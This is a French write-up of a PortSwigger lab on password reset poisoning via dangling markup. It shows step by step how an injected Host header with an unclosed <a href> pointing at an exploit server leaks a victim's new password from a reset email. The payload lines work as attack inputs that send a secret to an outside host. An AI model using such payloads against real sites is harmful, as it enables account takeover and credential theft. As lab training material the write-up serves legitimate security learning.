---
icon: globe
---

# Empoisonnement de la réinitialisation de mot de passe via dangling markup

### Password reset poisoning via dangling markup

{% embed url="https://portswigger.net/web-security/host-header/exploiting/password-reset-poisoning/lab-host-header-password-reset-poisoning-via-dangling-markup" %}

**Description du laboratoire**

Ce laboratoire est vulnérable à un **password reset poisoning via dangling markup**.\
En exploitant une mauvaise gestion du HTML dans l’email de réinitialisation, il est possible de détourner le lien envoyé à un utilisateur et de récupérer son nouveau mot de passe.

**Objectif :** se connecter au compte de **carlos**.

**Identifiants fournis :**

* Utilisateur : `wiener`
* Mot de passe : `peter`

<figure><img src="../../.gitbook/assets/{53BF6076-1161-46BC-92F4-BEDB5A2B8F23}.png" alt=""><figcaption></figcaption></figure>

Tous les emails peuvent être consultés via le client mail du **serveur d’exploitation**.

<figure><img src="../../.gitbook/assets/{83863EFF-544D-4553-9304-A5BE4598E57E}.png" alt=""><figcaption></figcaption></figure>

**Observation initiale**

Une fonctionnalité de réinitialisation de mot de passe est disponible.\
Après la demande, un email HTML est envoyé avec le contenu suivant :

{% code overflow="wrap" %}
```http
<p>Hello!</p><p>Please <a href='https://0a2e00ee040867fe812cd4f900e700cb.web-security-academy.net/login'>click here</a> to login with your new password: AGSoZyzfot</p><p>Thanks,<br/>Support team</p><i>This email has been scanned by the MacCarthy Email Security service</i>
```
{% endcode %}

Le lien de connexion est construit dynamiquement à partir de l’en-tête **Host** de la requête.

**Analyse du comportement**

Si l’on modifie l’en-tête Host pour y inclure un port arbitraire :

```http
Host: 0a2e00ee040867fe812cd4f900e700cb.web-security-academy.net:1234
```

Le port est correctement reflété dans l’email reçu.\
Cela confirme que la valeur de **Host** est intégrée sans validation stricte dans le HTML de l’email.

<figure><img src="../../.gitbook/assets/{44D69839-06A8-496E-864D-14534E60BC53}.png" alt=""><figcaption></figcaption></figure>

**Exploitation via dangling markup**

On injecte ensuite une valeur Host contenant une apostrophe, ce qui permet de casser l’attribut HTML :

```http
Host: 0a2e00ee040867fe812cd4f900e700cb.web-security-academy.net:1234'HELLOO
```

Le contenu est interprété par le client mail, ce qui indique une injection HTML exploitable.

<figure><img src="../../.gitbook/assets/{E94355E7-569F-4AFA-815B-811CBB438CA3}.png" alt=""><figcaption></figcaption></figure>

**Payload final**

On exploite ce comportement en ouvrant une balise `<a href>` sans la refermer correctement, afin que le reste du contenu de l’email (incluant le mot de passe) soit interprété comme faisant partie de l’URL :

```http
Host: 0a2e00ee040867fe812cd4f900e700cb.web-security-academy.net:1234' <a href="https://exploit-0aae00f3041e67018152d3fe010000c3.exploit-server.net/?
```

<figure><img src="../../.gitbook/assets/{B8A53E26-D351-439C-828E-0CE50E6139EB}.png" alt=""><figcaption></figcaption></figure>

**Résultat**

Lorsque l’email est généré et envoyé à **carlos**, le client mail interprète le HTML injecté.\
Le nouveau mot de passe est alors inclus dans l’URL et transmis automatiquement au **serveur d’exploitation**.

Le mot de passe de Carlos est récupéré depuis les logs du serveur, ce qui permet de se connecter à son compte et de valider le laboratoire.

<figure><img src="../../.gitbook/assets/{C488527E-7DDB-42FE-992B-31362FBF8064}.png" alt=""><figcaption></figcaption></figure>
